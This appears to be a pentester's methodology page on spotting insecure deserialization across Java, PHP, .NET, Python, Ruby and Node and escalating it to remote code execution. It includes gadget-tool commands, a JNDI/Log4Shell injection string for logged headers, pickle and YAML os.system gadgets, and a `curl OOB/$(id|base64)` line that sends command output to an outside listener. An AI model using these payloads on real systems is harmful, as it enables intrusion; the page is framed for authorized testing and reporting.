# Insecure Deserialization → RCE — spot it, gadget it, confirm it

Often an instant RCE, but entirely stack-specific. The skill is recognizing the blob
and reaching for the right gadget tool. Payloads & gadget commands:
[`../Payloads/deserialization.txt`](../Payloads/deserialization.txt). Authorized targets
only; confirm OOB before claiming RCE.

## Step 1 — spot the serialized blob
Look in cookies, hidden fields, params, caches, message queues, and API bodies:
| Marker | Format |
|---|---|
| `rO0AB...` / hex `ac ed 00 05` | Java (native serialization) |
| `O:8:"stdClass":...` `a:...` `s:...` | PHP `serialize()` |
| `AAEAAAD/////...` / `__VIEWSTATE=` | .NET BinaryFormatter / ViewState |
| `gASV...` / `cos\nsystem\n` | Python pickle |
| `\x04\x08` / `!ruby/object` | Ruby Marshal / YAML |
| `_$$ND_FUNC$$_` / JSON with `__proto__` | Node (node-serialize / proto pollution) |

## Step 2 — confirm the sink deserializes YOUR data (OOB first)
Never jump straight to an RCE chain. Use a **detection-only** gadget that just makes
a network callback:
- **Java:** `ysoserial URLDNS "http://OOB"` (DNS lookup only) or `jndi:dns://OOB`.
- **.NET/PHP/Python:** craft a benign gadget that curls/resolves your listener.
A callback for your token proves the data is deserialized → now escalate.

## Step 3 — gadget by stack
- **Java:** `ysoserial` (CommonsCollections1-7, CommonsBeanutils1, Spring, Hibernate,
  JRMPClient). JNDI/Log4Shell family via `marshalsec` LDAP/RMI (`${jndi:ldap://OOB/x}`
  in any logged field — User-Agent, XFF, Referer). `SerializationDumper` to inspect.
- **PHP:** `phpggc` (Laravel/Symfony/Monolog/Guzzle/WordPress chains). Manual POI via
  `__wakeup`/`__destruct`/`__toString`. `phar://` deserialization on any file op
  against an uploaded polyglot phar.
- **.NET:** `ysoserial.net` (TypeConfuseDelegate, etc.); ViewState with no MAC or a
  leaked machineKey; watch `TypeNameHandling.All` in Json.NET.
- **Python:** `pickle.loads` on attacker data (`__reduce__` → `os.system`); PyYAML
  `yaml.load` without SafeLoader (`!!python/object/apply:os.system`).
- **Ruby:** `Marshal.load` / unsafe YAML universal gadget; Rails secret → cookie forgery.
- **Node:** `node-serialize` IIFE; or prototype-pollution → gadget (`prototype_pollution.txt`).

## Step 4 — find the entry point
Deserialization hides in: session cookies, "remember me" tokens, SAML/ViewState,
JMS/AMQP/Kafka messages, RMI/JMX/T3 (WebLogic), caches (Redis/Memcached storing
serialized objects), file uploads parsed as objects, and inter-service RPC.

## Step 5 — escalate carefully
Once OOB-confirmed, demonstrate RCE with a benign command (`id`, `hostname`,
`curl OOB/$(id|base64)`) — do not run destructive or data-exfil commands on production.

## Reporting
Lead with the OOB evidence (listener log for your token), the exact sink/parameter,
the format, and a benign RCE proof. Note the gadget/library so the vendor can fix the
root cause. This is almost always Critical.
